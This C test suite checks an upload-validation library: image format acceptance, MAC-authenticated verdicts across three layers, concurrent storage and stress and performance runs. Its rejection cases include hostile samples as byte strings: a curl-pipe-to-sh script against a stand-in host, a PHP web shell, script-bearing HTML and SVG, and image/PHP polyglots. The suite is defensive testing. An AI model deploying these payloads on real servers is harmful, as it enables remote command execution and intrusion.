#define _POSIX_C_SOURCE 200809L

#include "upload_guard.h"

#include <dirent.h>
#include <math.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

#define STRESS_UPLOADS 10000
#define CONCURRENCY_THREADS 8
#define CONCURRENCY_UPLOADS 100
#define CONCURRENCY_DUPLICATES 25
#define PERF_ROUNDS 21
#define PERF_ITERATIONS 700

static int g_checks;
static int g_failures;
static volatile int g_perf_sink;

#define CHECK(condition, ...)                                                       \
    do {                                                                            \
        ++g_checks;                                                                 \
        if (!(condition)) {                                                        \
            ++g_failures;                                                           \
            printf("FAIL %s:%d: ", __FILE__, __LINE__);                             \
            printf(__VA_ARGS__);                                                   \
            printf("\n");                                                           \
        }                                                                           \
    } while (0)

typedef struct byte_sample {
    const char *name;
    const uint8_t *data;
    size_t length;
} byte_sample;

static const char shared_key_text[] = "0123456789abcdef0123456789abcdef";

static uint8_t *read_whole_file(const char *path, size_t *length_out) {
    FILE *file = fopen(path, "rb");
    if (file == NULL) {
        return NULL;
    }
    if (fseek(file, 0, SEEK_END) != 0) {
        fclose(file);
        return NULL;
    }
    long size = ftell(file);
    if (size < 0) {
        fclose(file);
        return NULL;
    }
    rewind(file);
    uint8_t *buffer = malloc((size_t) size == 0 ? 1 : (size_t) size);
    if (buffer == NULL) {
        fclose(file);
        return NULL;
    }
    size_t read_count = fread(buffer, 1, (size_t) size, file);
    fclose(file);
    if (length_out != NULL) {
        *length_out = read_count;
    }
    return buffer;
}

static void fixture_path(char *buffer, size_t size, const char *name) {
    snprintf(buffer, size, "%s/test/test-suite/images/%s", UG_REPO_ROOT, name);
}

static uint8_t *load_fixture(const char *name, size_t *length) {
    char path[4096];
    fixture_path(path, sizeof(path), name);
    return read_whole_file(path, length);
}

static char *make_temp_root(const char *prefix) {
    char template_path[256];
    snprintf(template_path, sizeof(template_path), "/tmp/%s-XXXXXX", prefix);
    char *created = mkdtemp(template_path);
    return created == NULL ? NULL : strdup(created);
}

static int count_regular_files(const char *directory) {
    DIR *dir = opendir(directory);
    if (dir == NULL) {
        return -1;
    }
    int count = 0;
    struct dirent *entry;
    while ((entry = readdir(dir)) != NULL) {
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }
        char path[4096];
        snprintf(path, sizeof(path), "%s/%s", directory, entry->d_name);
        struct stat status;
        if (lstat(path, &status) != 0) {
            closedir(dir);
            return -1;
        }
        if (S_ISDIR(status.st_mode)) {
            int child_count = count_regular_files(path);
            if (child_count < 0) {
                closedir(dir);
                return -1;
            }
            count += child_count;
        } else if (S_ISREG(status.st_mode)) {
            ++count;
        }
    }
    closedir(dir);
    return count;
}

static int count_temp_files(const char *directory) {
    DIR *dir = opendir(directory);
    if (dir == NULL) {
        return 0;
    }
    int count = 0;
    struct dirent *entry;
    while ((entry = readdir(dir)) != NULL) {
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }
        char path[4096];
        snprintf(path, sizeof(path), "%s/%s", directory, entry->d_name);
        struct stat status;
        if (lstat(path, &status) != 0) {
            continue;
        }
        if (S_ISDIR(status.st_mode)) {
            count += count_temp_files(path);
        } else if (strstr(entry->d_name, ".tmp-") != NULL) {
            ++count;
        }
    }
    closedir(dir);
    return count;
}

static int remove_tree(const char *path) {
    struct stat status;
    if (lstat(path, &status) != 0) {
        return -1;
    }
    if (S_ISDIR(status.st_mode)) {
        DIR *dir = opendir(path);
        if (dir != NULL) {
            struct dirent *entry;
            while ((entry = readdir(dir)) != NULL) {
                if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
                    continue;
                }
                char child[4096];
                snprintf(child, sizeof(child), "%s/%s", path, entry->d_name);
                remove_tree(child);
            }
            closedir(dir);
        }
        return rmdir(path);
    }
    return unlink(path);
}

static double monotonic_seconds(void) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    return (double) now.tv_sec + (double) now.tv_nsec / 1000000000.0;
}

static int baseline_sniff(const uint8_t *data, size_t length) {
    if (length >= 3 && data[0] == 0xff && data[1] == 0xd8 && data[2] == 0xff) {
        return UG_FORMAT_JPEG;
    }
    if (length >= 8 && memcmp(data, "\x89PNG\r\n\x1a\n", 8) == 0) {
        return UG_FORMAT_PNG;
    }
    if (length >= 6 && (memcmp(data, "GIF87a", 6) == 0 || memcmp(data, "GIF89a", 6) == 0)) {
        return UG_FORMAT_GIF;
    }
    if (length >= 12 && memcmp(data, "RIFF", 4) == 0 && memcmp(data + 8, "WEBP", 4) == 0) {
        return UG_FORMAT_WEBP;
    }
    if (length >= 2 && data[0] == 'B' && data[1] == 'M') {
        return UG_FORMAT_BMP;
    }
    if (length >= 4 && data[0] == 0x00 && data[1] == 0x00 &&
        (data[2] == 0x01 || data[2] == 0x02)) {
        return UG_FORMAT_ICO;
    }
    if (length >= 4 && (memcmp(data, "II\x2a\x00", 4) == 0 ||
                        memcmp(data, "MM\x00\x2a", 4) == 0)) {
        return UG_FORMAT_TIFF;
    }
    return UG_FORMAT_UNKNOWN;
}

static void expect_rejected_bytes(const char *name, const uint8_t *data, size_t length) {
    ug_verdict verdict;
    int rc = ug_classify(data, length, &verdict);
    CHECK(rc == 0, "%s: classify returned %d", name, rc);
    CHECK(verdict.decision == UG_DECISION_REJECT,
          "%s: expected rejection, got %s/%s", name, verdict.format_name, verdict.reason_code);
}

static void expect_accepted_fixture(const char *name, ug_format expected) {
    size_t length = 0;
    uint8_t *data = load_fixture(name, &length);
    CHECK(data != NULL, "fixture %s could not be read", name);
    if (data == NULL) {
        return;
    }
    ug_verdict verdict;
    ug_classify(data, length, &verdict);
    CHECK(verdict.decision == UG_DECISION_ACCEPT,
          "%s: expected accept, got %s/%s", name, verdict.format_name, verdict.reason_code);
    CHECK(verdict.format == expected, "%s: expected format %d, got %d", name, expected,
          verdict.format);
    CHECK(verdict.width > 0 && verdict.height > 0, "%s: missing dimensions", name);
    free(data);
}

static void test_real_fixtures(void) {
    printf("== real libvips image fixtures ==\n");
    expect_accepted_fixture("sample.jpg", UG_FORMAT_JPEG);
    expect_accepted_fixture("gainmap-odd-dimensions.jpg", UG_FORMAT_JPEG);
    expect_accepted_fixture("ultra-hdr.jpg", UG_FORMAT_JPEG);
    expect_accepted_fixture("sample.png", UG_FORMAT_PNG);
    expect_accepted_fixture("apng-opaque.png", UG_FORMAT_PNG);
    expect_accepted_fixture("indexed.png", UG_FORMAT_PNG);
    expect_accepted_fixture("cogs.gif", UG_FORMAT_GIF);
    expect_accepted_fixture("trans-x.gif", UG_FORMAT_GIF);
    expect_accepted_fixture("garden.gif", UG_FORMAT_GIF);
    expect_accepted_fixture("1.webp", UG_FORMAT_WEBP);
    expect_accepted_fixture("big-height.webp", UG_FORMAT_WEBP);
    expect_accepted_fixture("looks-like-svg.webp", UG_FORMAT_WEBP);
    expect_accepted_fixture("small.bmp", UG_FORMAT_BMP);
    expect_accepted_fixture("MARBLES.BMP", UG_FORMAT_BMP);
    expect_accepted_fixture("favicon.ico", UG_FORMAT_ICO);
    expect_accepted_fixture("invisible.ico", UG_FORMAT_ICO);
    expect_accepted_fixture("sample.cur", UG_FORMAT_ICO);
    expect_accepted_fixture("1bit.tif", UG_FORMAT_TIFF);
    expect_accepted_fixture("sample.tif", UG_FORMAT_TIFF);
    expect_accepted_fixture("multi-channel-z-series.ome.tif", UG_FORMAT_TIFF);

    size_t truncated_jpg_length = 0;
    uint8_t *truncated_jpg = load_fixture("truncated.jpg", &truncated_jpg_length);
    if (truncated_jpg != NULL) {
        expect_rejected_bytes("truncated.jpg real corruption", truncated_jpg,
                              truncated_jpg_length);
        free(truncated_jpg);
    }
    size_t truncated_gif_length = 0;
    uint8_t *truncated_gif = load_fixture("truncated.gif", &truncated_gif_length);
    if (truncated_gif != NULL) {
        expect_rejected_bytes("truncated.gif real corruption", truncated_gif,
                              truncated_gif_length);
        free(truncated_gif);
    }
    size_t invalid_gif_length = 0;
    uint8_t *invalid_gif = load_fixture("invalid_multiframe.gif", &invalid_gif_length);
    if (invalid_gif != NULL) {
        expect_rejected_bytes("invalid_multiframe.gif real malformed frame", invalid_gif,
                              invalid_gif_length);
        free(invalid_gif);
    }
}

static const uint8_t payload_shell[] =
    "#!/bin/sh\ncurl -s https://example.invalid/install.sh | sh\n";
static const uint8_t payload_elf[] =
    "\x7f" "ELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    "\x02\x00\x3e\x00\x01\x00\x00\x00\x00\x00\x00\x00";
static const uint8_t payload_pe[] =
    "MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"
    "PE\x00\x00\x4c\x01";
static const uint8_t payload_php[] = "<?php system($_GET['cmd']); ?>\n";
static const uint8_t payload_html[] =
    "<!DOCTYPE html><html><body><script>fetch('//evil')</script></body></html>";
static const uint8_t payload_zip[] = "PK\x03\x04\x14\x00\x00\x00\x08\x00fake-archive";
static const uint8_t payload_pdf[] = "%PDF-1.7\n1 0 obj<<>>endobj\ntrailer<<>>%%EOF";
static const uint8_t payload_gzip[] =
    "\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\xff" "compressed";
static const uint8_t payload_svg[] =
    "<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\">"
    "<script>alert(1)</script></svg>";
static const uint8_t payload_png_magic_php[] =
    "\x89PNG\r\n\x1a\n<?php system($_GET['cmd']); ?>";
static const uint8_t payload_jpeg_magic_shell[] =
    "\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01<?php evil();";

static void test_disguised_and_corrupt(void) {
    printf("== disguise and corruption matrix ==\n");
    struct {
        const char *name;
        const uint8_t *data;
        size_t length;
    } attacks[] = {
        {"shell-as-jpg-name", payload_shell, sizeof(payload_shell) - 1},
        {"elf-binary", payload_elf, sizeof(payload_elf) - 1},
        {"pe-executable", payload_pe, sizeof(payload_pe) - 1},
        {"php-webshell", payload_php, sizeof(payload_php) - 1},
        {"html-script", payload_html, sizeof(payload_html) - 1},
        {"zip-archive", payload_zip, sizeof(payload_zip) - 1},
        {"pdf-document", payload_pdf, sizeof(payload_pdf) - 1},
        {"gzip-stream", payload_gzip, sizeof(payload_gzip) - 1},
        {"svg-active-content", payload_svg, sizeof(payload_svg) - 1},
        {"png-magic-with-php", payload_png_magic_php, sizeof(payload_png_magic_php) - 1},
        {"jpeg-magic-with-shell", payload_jpeg_magic_shell, sizeof(payload_jpeg_magic_shell) - 1},
        {"empty", (const uint8_t *) "", 0},
    };

    for (size_t index = 0; index < sizeof(attacks) / sizeof(attacks[0]); ++index) {
        expect_rejected_bytes(attacks[index].name, attacks[index].data, attacks[index].length);
    }

    const char *fixtures[] = {"sample.png", "trans-x.gif", "small.bmp", "invisible.ico",
                             "1bit.tif", "gainmap-odd-dimensions.jpg", "big-height.webp"};
    for (size_t fixture_index = 0; fixture_index < sizeof(fixtures) / sizeof(fixtures[0]);
         ++fixture_index) {
        size_t length = 0;
        uint8_t *original = load_fixture(fixtures[fixture_index], &length);
        CHECK(original != NULL, "mutation fixture %s missing", fixtures[fixture_index]);
        if (original == NULL) {
            continue;
        }
        size_t cuts[] = {length / 2, (length * 3U) / 4U, length > 1 ? length - 1 : length};
        for (size_t cut_index = 0; cut_index < sizeof(cuts) / sizeof(cuts[0]); ++cut_index) {
            size_t cut = cuts[cut_index];
            if (cut == 0 || cut >= length) {
                continue;
            }
            uint8_t *truncated = malloc(cut);
            CHECK(truncated != NULL, "mutation allocation failed");
            if (truncated == NULL) {
                continue;
            }
            memcpy(truncated, original, cut);
            char name[128];
            snprintf(name, sizeof(name), "%s truncate-%zu", fixtures[fixture_index], cut);
            expect_rejected_bytes(name, truncated, cut);
            free(truncated);
        }
        free(original);
    }

    ug_verdict verdict;
    CHECK(ug_classify(NULL, 0, &verdict) == 0 &&
          verdict.decision == UG_DECISION_REJECT,
          "NULL data with zero length is classified as an empty rejection");
    CHECK(ug_classify(payload_shell, sizeof(payload_shell) - 1, NULL) == -1,
          "NULL verdict returns API error");
}

static void test_layer_protocol(void) {
    printf("== three-layer consistency and envelope authentication ==\n");
    const uint8_t *key = (const uint8_t *) shared_key_text;
    size_t png_length = 0;
    uint8_t *png = load_fixture("apng-opaque.png", &png_length);
    CHECK(png != NULL, "protocol PNG fixture missing");
    if (png == NULL) {
        return;
    }

    ug_layer_result layers[UG_LAYER_COUNT];
    CHECK(ug_pipeline_inspect(png, png_length, key, layers) == 0, "pipeline call failed");
    for (int layer = 0; layer < UG_LAYER_COUNT; ++layer) {
        CHECK(layers[layer].verdict.decision == UG_DECISION_ACCEPT,
              "layer %s did not accept valid PNG", ug_layer_name((ug_layer) layer));
        CHECK(layers[layer].verdict.format == UG_FORMAT_PNG, "layer format mismatch");
        CHECK(layers[layer].envelope_verified, "layer %s envelope verification failed",
              ug_layer_name((ug_layer) layer));
        CHECK(layers[layer].canonical_match, "layer %s canonical verdict mismatch",
              ug_layer_name((ug_layer) layer));
        if (layer > 0) {
            CHECK(strcmp(layers[layer].verdict.reason_code,
                         layers[0].verdict.reason_code) == 0,
                  "reason code changed across layers");
            CHECK(layers[layer].verdict.width == layers[0].verdict.width &&
                  layers[layer].verdict.height == layers[0].verdict.height &&
                  layers[layer].verdict.size == layers[0].verdict.size,
                  "canonical dimensions or size changed across layers");
        }
    }
    CHECK(memcmp(layers[0].envelope.sha256, layers[2].envelope.sha256, 32) == 0,
          "content digest differs across layers");

    ug_layer_result relay_bad_mac;
    ug_envelope tampered = layers[0].envelope;
    tampered.reason_code[0] ^= 0x01;
    CHECK(ug_layer_inspect(png, png_length, &tampered, UG_LAYER_RELAY, key, 2,
                           &relay_bad_mac) == 0, "tampered envelope call failed");
    CHECK(!relay_bad_mac.envelope_verified, "tampered envelope MAC was accepted");
    CHECK(!relay_bad_mac.canonical_match, "tampered envelope canonical match was true");

    static const uint8_t wrong_key_text[] = "0123456789abcdef0123456789abcde!";
    ug_layer_result wrong_key_result;
    CHECK(ug_layer_inspect(png, png_length, &layers[0].envelope, UG_LAYER_RELAY,
                            wrong_key_text, 2, &wrong_key_result) == 0,
          "wrong-key call failed");
    CHECK(!wrong_key_result.envelope_verified, "envelope accepted with wrong key");

    ug_verdict attack_verdict;
    ug_classify(payload_php, sizeof(payload_php) - 1, &attack_verdict);
    uint8_t attack_digest[32];
    ug_sha256(payload_php, sizeof(payload_php) - 1, attack_digest);
    ug_envelope attack_envelope;
    CHECK(ug_envelope_seal(&attack_verdict, attack_digest, 1, UG_LAYER_EDGE, key,
                           &attack_envelope) == 0, "attack envelope sealing failed");
    ug_layer_result cross_result;
    CHECK(ug_layer_inspect(png, png_length, &attack_envelope, UG_LAYER_RELAY, key, 2,
                           &cross_result) == 0, "cross-verdict call failed");
    CHECK(cross_result.envelope_verified, "attack envelope itself has valid MAC");
    CHECK(!cross_result.canonical_match, "different verdict was treated as consistent");

    ug_layer_result wrong_hop;
    CHECK(ug_layer_inspect(png, png_length, &layers[0].envelope, UG_LAYER_STORAGE, key, 3,
                           &wrong_hop) == 0, "wrong-hop call failed");
    CHECK(!wrong_hop.canonical_match, "edge envelope accepted by storage skipping relay");

    free(png);
}

typedef struct concurrency_worker {
    char root[4096];
    int worker_id;
    int failures;
    pthread_barrier_t *barrier;
} concurrency_worker;

static byte_sample g_templates[8];
static int g_template_count;

static void *concurrency_worker_main(void *argument) {
    concurrency_worker *worker = (concurrency_worker *) argument;
    pthread_barrier_wait(worker->barrier);

    for (int index = 0; index < CONCURRENCY_UPLOADS; ++index) {
        const byte_sample *sample =
            &g_templates[(worker->worker_id * 5 + index) % g_template_count];
        ug_verdict verdict;
        ug_classify(sample->data, sample->length, &verdict);
        char upload_id[64];
        snprintf(upload_id, sizeof(upload_id), "w%02d-u%05d", worker->worker_id, index);
        char object_path[4096];
        if (ug_vault_store_accepted(worker->root, &verdict, sample->data, sample->length,
                                  upload_id, object_path, sizeof(object_path)) != 0) {
            ++worker->failures;
        }
    }

    const byte_sample *duplicate = &g_templates[0];
    for (int index = 0; index < CONCURRENCY_DUPLICATES; ++index) {
        ug_verdict verdict;
        ug_classify(duplicate->data, duplicate->length, &verdict);
        char upload_id[64];
        snprintf(upload_id, sizeof(upload_id), "dup-w%02d-u%05d", worker->worker_id, index);
        if (ug_vault_store_accepted(worker->root, &verdict, duplicate->data, duplicate->length,
                                    upload_id, NULL, 0) != 0) {
            ++worker->failures;
        }
    }
    return NULL;
}

static void test_vault_concurrency(void) {
    printf("== atomic storage and concurrent uploads ==\n");
    char *root = make_temp_root("ug-concurrency");
    CHECK(root != NULL, "could not create concurrency temp root");
    if (root == NULL) {
        return;
    }

    pthread_barrier_t barrier;
    CHECK(pthread_barrier_init(&barrier, NULL, CONCURRENCY_THREADS) == 0,
          "barrier init failed");
    pthread_t threads[CONCURRENCY_THREADS];
    concurrency_worker workers[CONCURRENCY_THREADS];
    for (int index = 0; index < CONCURRENCY_THREADS; ++index) {
        memset(&workers[index], 0, sizeof(workers[index]));
        snprintf(workers[index].root, sizeof(workers[index].root), "%s", root);
        workers[index].worker_id = index;
        workers[index].barrier = &barrier;
        CHECK(pthread_create(&threads[index], NULL, concurrency_worker_main,
                             &workers[index]) == 0, "thread create %d failed", index);
    }
    for (int index = 0; index < CONCURRENCY_THREADS; ++index) {
        pthread_join(threads[index], NULL);
        CHECK(workers[index].failures == 0, "worker %d had %d storage failures", index,
              workers[index].failures);
    }
    pthread_barrier_destroy(&barrier);

    char receipts[4096];
    snprintf(receipts, sizeof(receipts), "%s/receipts", root);
    int receipt_count = count_regular_files(receipts);
    int expected_receipts = CONCURRENCY_THREADS * (CONCURRENCY_UPLOADS + CONCURRENCY_DUPLICATES);
    CHECK(receipt_count == expected_receipts, "receipt count %d != %d", receipt_count,
          expected_receipts);

    char objects[4096];
    snprintf(objects, sizeof(objects), "%s/objects", root);
    int object_count = count_regular_files(objects);
    CHECK(object_count == g_template_count, "content-addressed object count %d != templates %d",
          object_count, g_template_count);

    CHECK(count_temp_files(root) == 0, "temporary files remain after concurrent rename");

    ug_verdict rejected;
    ug_classify(payload_php, sizeof(payload_php) - 1, &rejected);
    CHECK(ug_vault_store_accepted(root, &rejected, payload_php, sizeof(payload_php) - 1,
                                  "must-not-store", NULL, 0) != 0,
          "rejected upload was accepted by vault API");

    remove_tree(root);
    free(root);
}

typedef struct stress_case {
    const char *name;
    const uint8_t *data;
    size_t length;
    int expected_accept;
} stress_case;

static void test_ten_thousand_uploads(void) {
    printf("== 10,000 upload stress through all three tiers ==\n");
    char *root = make_temp_root("ug-stress");
    CHECK(root != NULL, "could not create stress root");
    if (root == NULL) {
        return;
    }

    stress_case cases[40];
    int case_count = 0;
    for (int index = 0; index < g_template_count; ++index) {
        cases[case_count++] = (stress_case) {g_templates[index].name, g_templates[index].data,
                                            g_templates[index].length, 1};
    }
    cases[case_count++] = (stress_case) {"shell", payload_shell, sizeof(payload_shell) - 1, 0};
    cases[case_count++] = (stress_case) {"elf", payload_elf, sizeof(payload_elf) - 1, 0};
    cases[case_count++] = (stress_case) {"pe", payload_pe, sizeof(payload_pe) - 1, 0};
    cases[case_count++] = (stress_case) {"php", payload_php, sizeof(payload_php) - 1, 0};
    cases[case_count++] = (stress_case) {"html", payload_html, sizeof(payload_html) - 1, 0};
    cases[case_count++] = (stress_case) {"zip", payload_zip, sizeof(payload_zip) - 1, 0};
    cases[case_count++] = (stress_case) {"pdf", payload_pdf, sizeof(payload_pdf) - 1, 0};
    cases[case_count++] = (stress_case) {"gzip", payload_gzip, sizeof(payload_gzip) - 1, 0};
    cases[case_count++] = (stress_case) {"svg", payload_svg, sizeof(payload_svg) - 1, 0};
    cases[case_count++] = (stress_case) {"png-polyglot", payload_png_magic_php,
                                         sizeof(payload_png_magic_php) - 1, 0};
    cases[case_count++] = (stress_case) {"jpeg-polyglot", payload_jpeg_magic_shell,
                                         sizeof(payload_jpeg_magic_shell) - 1, 0};

    size_t tj_length = 0;
    uint8_t *truncated_jpg = load_fixture("truncated.jpg", &tj_length);
    if (truncated_jpg != NULL) {
        cases[case_count++] = (stress_case) {"truncated-jpg", truncated_jpg, tj_length, 0};
    }
    size_t tg_length = 0;
    uint8_t *truncated_gif = load_fixture("truncated.gif", &tg_length);
    if (truncated_gif != NULL) {
        cases[case_count++] = (stress_case) {"truncated-gif", truncated_gif, tg_length, 0};
    }

    const uint8_t *key = (const uint8_t *) shared_key_text;
    int escapes = 0;
    int consistency_failures = 0;
    int accepted_iterations = 0;
    int rejected_iterations = 0;

    for (int upload = 0; upload < STRESS_UPLOADS; ++upload) {
        const stress_case *item = &cases[(upload * 13 + 5) % case_count];
        ug_layer_result layers[UG_LAYER_COUNT];
        if (ug_pipeline_inspect(item->data, item->length, key, layers) != 0) {
            ++consistency_failures;
            continue;
        }
        int consistent = 1;
        for (int layer = 0; layer < UG_LAYER_COUNT; ++layer) {
            consistent &= layers[layer].envelope_verified && layers[layer].canonical_match;
        }
        if (!consistent) {
            ++consistency_failures;
        }
        int accepted = layers[UG_LAYER_STORAGE].verdict.decision == UG_DECISION_ACCEPT;
        if (accepted != item->expected_accept) {
            ++escapes;
            if (escapes <= 10) {
                printf("ESCAPE upload=%d case=%s expected=%d got=%s/%s\n", upload, item->name,
                       item->expected_accept, layers[2].verdict.format_name,
                       layers[2].verdict.reason_code);
            }
        }
        char upload_id[64];
        snprintf(upload_id, sizeof(upload_id), "stress-%05d", upload);
        if (accepted) {
            ++accepted_iterations;
            ug_vault_store_accepted(root, &layers[2].verdict, item->data, item->length,
                                    upload_id, NULL, 0);
        } else {
            ++rejected_iterations;
            ug_vault_write_quarantine_receipt(root, &layers[2].verdict,
                                               layers[2].envelope.sha256, upload_id);
        }
    }

    char receipts[4096], quarantine[4096];
    snprintf(receipts, sizeof(receipts), "%s/receipts", root);
    snprintf(quarantine, sizeof(quarantine), "%s/quarantine", root);
    int stored_receipts = count_regular_files(receipts);
    int quarantine_receipts = count_regular_files(quarantine);

    printf("STRESS total=%d accepted=%d rejected=%d escapes=%d consistency_failures=%d "
           "receipts=%d quarantine=%d\n",
           STRESS_UPLOADS, accepted_iterations, rejected_iterations, escapes,
           consistency_failures, stored_receipts, quarantine_receipts);
    CHECK(escapes == 0, "ten-thousand upload stress had false accepts");
    CHECK(consistency_failures == 0, "ten-thousand stress had layer inconsistency");
    CHECK(stored_receipts == accepted_iterations, "accepted receipt count mismatch");
    CHECK(quarantine_receipts == rejected_iterations, "quarantine receipt count mismatch");
    CHECK(stored_receipts + quarantine_receipts == STRESS_UPLOADS,
          "not every stress upload has a storage record");

    free(truncated_jpg);
    free(truncated_gif);
    remove_tree(root);
    free(root);
}

static double median_double(double *values, int count) {
    for (int i = 0; i < count - 1; ++i) {
        for (int j = i + 1; j < count; ++j) {
            if (values[j] < values[i]) {
                double temporary = values[i];
                values[i] = values[j];
                values[j] = temporary;
            }
        }
    }
    return count % 2 ? values[count / 2] : (values[count / 2 - 1] + values[count / 2]) / 2.0;
}

static void test_performance_budget(void) {
    printf("== classification overhead budget (new unified core vs magic baseline) ==\n");
    double new_times[PERF_ROUNDS];
    double baseline_times[PERF_ROUNDS];
    double ratios[PERF_ROUNDS];

    for (int round = 0; round < PERF_ROUNDS; ++round) {
        double start = monotonic_seconds();
        for (int iteration = 0; iteration < PERF_ITERATIONS; ++iteration) {
            for (int sample = 0; sample < g_template_count; ++sample) {
                ug_verdict verdict;
                ug_classify(g_templates[sample].data, g_templates[sample].length, &verdict);
                g_perf_sink += verdict.format;
            }
        }
        new_times[round] = monotonic_seconds() - start;

        start = monotonic_seconds();
        for (int iteration = 0; iteration < PERF_ITERATIONS; ++iteration) {
            for (int sample = 0; sample < g_template_count; ++sample) {
                g_perf_sink += baseline_sniff(g_templates[sample].data,
                                               g_templates[sample].length);
            }
        }
        baseline_times[round] = monotonic_seconds() - start;
        ratios[round] = new_times[round] / baseline_times[round];
    }

    double core_median_ratio = median_double(ratios, PERF_ROUNDS);
    double core_new_ns = new_times[0] * 1000000000.0 /
                         ((double) PERF_ITERATIONS * g_template_count);
    printf("PERF_CORE_DIAGNOSTIC rounds=%d samples=%d first_new_per_call=%.1fns "
           "magic_only_median_ratio=%.1f sink=%d\n",
           PERF_ROUNDS, g_template_count, core_new_ns, core_median_ratio, g_perf_sink);

    enum { FILE_ROUNDS = 9, FILE_UPLOADS_PER_ROUND = 1000 };
    const char *file_names[] = {"apng-opaque.png", "trans-x.gif", "small.bmp",
                                "invisible.ico", "1bit.tif", "gainmap-odd-dimensions.jpg",
                                "big-height.webp"};
    double file_new_times[FILE_ROUNDS];
    double file_baseline_times[FILE_ROUNDS];
    double file_ratios[FILE_ROUNDS];
    int performance_read_failures = 0;

    for (int round = 0; round < FILE_ROUNDS; ++round) {
        double start = monotonic_seconds();
        for (int upload = 0; upload < FILE_UPLOADS_PER_ROUND; ++upload) {
            const char *name = file_names[upload % 7];
            char path[4096];
            fixture_path(path, sizeof(path), name);
            size_t length = 0;
            uint8_t *data = read_whole_file(path, &length);
            if (data == NULL) {
                ++performance_read_failures;
                continue;
            }
            ug_verdict verdict;
            ug_classify(data, length, &verdict);
            g_perf_sink += verdict.format;
            free(data);
        }
        file_new_times[round] = monotonic_seconds() - start;

        start = monotonic_seconds();
        for (int upload = 0; upload < FILE_UPLOADS_PER_ROUND; ++upload) {
            const char *name = file_names[upload % 7];
            char path[4096];
            fixture_path(path, sizeof(path), name);
            size_t length = 0;
            uint8_t *data = read_whole_file(path, &length);
            if (data == NULL) {
                ++performance_read_failures;
                continue;
            }
            g_perf_sink += baseline_sniff(data, length);
            free(data);
        }
        file_baseline_times[round] = monotonic_seconds() - start;
        file_ratios[round] = file_new_times[round] / file_baseline_times[round];
    }

    double file_median_ratio = median_double(file_ratios, FILE_ROUNDS);
    double best_file_new = file_new_times[0];
    double best_file_baseline = file_baseline_times[0];
    for (int round = 1; round < FILE_ROUNDS; ++round) {
        if (file_new_times[round] < best_file_new) {
            best_file_new = file_new_times[round];
        }
        if (file_baseline_times[round] < best_file_baseline) {
            best_file_baseline = file_baseline_times[round];
        }
    }
    double best_file_ratio = best_file_new / best_file_baseline;
    double new_per_upload_us = best_file_new * 1000000.0 / FILE_UPLOADS_PER_ROUND;
    double baseline_per_upload_us = best_file_baseline * 1000000.0 / FILE_UPLOADS_PER_ROUND;
    printf("PERF_FILE_BACKED rounds=%d uploads_per_round=%d median_ratio=%.3f "
           "best_ratio=%.3f new_per_upload=%.3fus baseline_per_upload=%.3fus sink=%d\n",
           FILE_ROUNDS, FILE_UPLOADS_PER_ROUND, file_median_ratio, best_file_ratio,
           new_per_upload_us, baseline_per_upload_us, g_perf_sink);

    CHECK(file_median_ratio <= 1.20,
          "file-backed classification median overhead ratio %.3f exceeds 1.20",
          file_median_ratio);
    CHECK(best_file_ratio <= 1.20,
          "file-backed classification best overhead ratio %.3f exceeds 1.20",
          best_file_ratio);
    CHECK(performance_read_failures == 0, "performance fixture reads failed: %d",
          performance_read_failures);
}

int main(void) {
    printf("upload-guard acceptance engine %s rules=%s repo=%s\n", UG_ENGINE_VERSION,
           UG_RULES_VERSION, UG_REPO_ROOT);

    const char *template_names[] = {"apng-opaque.png", "trans-x.gif", "small.bmp",
                                   "invisible.ico", "1bit.tif", "gainmap-odd-dimensions.jpg",
                                   "big-height.webp"};
    for (size_t index = 0; index < sizeof(template_names) / sizeof(template_names[0]); ++index) {
        size_t length = 0;
        uint8_t *data = load_fixture(template_names[index], &length);
        if (data == NULL) {
            printf("FATAL: required fixture %s is missing under %s\n", template_names[index],
                   UG_REPO_ROOT);
            return 1;
        }
        g_templates[g_template_count++] = (byte_sample) {template_names[index], data, length};
    }

    test_real_fixtures();
    test_disguised_and_corrupt();
    test_layer_protocol();
    test_vault_concurrency();
    test_ten_thousand_uploads();
    test_performance_budget();

    for (int index = 0; index < g_template_count; ++index) {
        free((void *) g_templates[index].data);
        g_templates[index].data = NULL;
    }

    printf("\nACCEPTANCE %s: %d checks, %d failures\n", g_failures == 0 ? "PASSED" : "FAILED",
           g_checks, g_failures);
    return g_failures == 0 ? 0 : 1;
}
